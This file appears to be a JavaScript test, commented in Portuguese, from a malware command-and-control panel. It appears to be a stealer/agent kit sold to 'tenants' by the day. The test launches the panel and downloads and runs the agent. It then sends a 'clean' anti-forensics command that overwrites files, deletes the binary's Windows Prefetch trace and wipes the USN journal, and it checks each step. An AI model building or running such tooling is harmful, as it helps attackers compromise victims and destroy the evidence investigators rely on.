// language: JavaScript (ESM), file: painel/tools/test-antiforense.mjs
// Prova o comando clean novo:
//   - apaga com sobrescrita o caminho pedido;
//   - remove Prefetch so do nosso binario (arquivo de teste com nosso nome);
//   - zera o USN journal (admin);
//   - devolve o detalhe de cada passo.

import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8991 + Math.floor(Math.random() * 8);
const TOKEN = 'af' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-af-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'AntiForense', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    // alvo do apagamento seguro
    const alvoArquivo = path.join(DIR, 'rastro.txt');
    fs.writeFileSync(alvoArquivo, 'conteudo que nao pode sobreviver');
    // prefetch falso com o nome do nosso binario
    const prefetch = path.join(process.env.WINDIR || 'C:\\Windows', 'Prefetch', 'FINALIZAD0-TEST.pf');
    let prefetchCriado = false;
    try { fs.writeFileSync(prefetch, 'PF'); prefetchCriado = true; } catch { /* sem admin */ }

    const payloadClean = { logs: false, paths: alvoArquivo };
    const confirmClean = await json('/api/client/confirm?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'clean', payload: payloadClean }),
    });
    const cmd = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'clean', payload: payloadClean, confirm: confirmClean.corpo && confirmClean.corpo.confirm }),
    });
    const rid = cmd.corpo && cmd.corpo.request_id;
    let resultado = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { resultado = r.corpo; break; }
    }
    check('clean respondeu', Boolean(resultado && resultado.ok), resultado ? JSON.stringify(resultado).slice(0, 120) : 'sem resposta');
    check('arquivo apagado com sobrescrita', !fs.existsSync(alvoArquivo));
    if (prefetchCriado) check('prefetch do nosso binario removido', !fs.existsSync(prefetch));
    check('USN journal zerado', Boolean(resultado && resultado.detalhe && resultado.detalhe.usn === true));
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
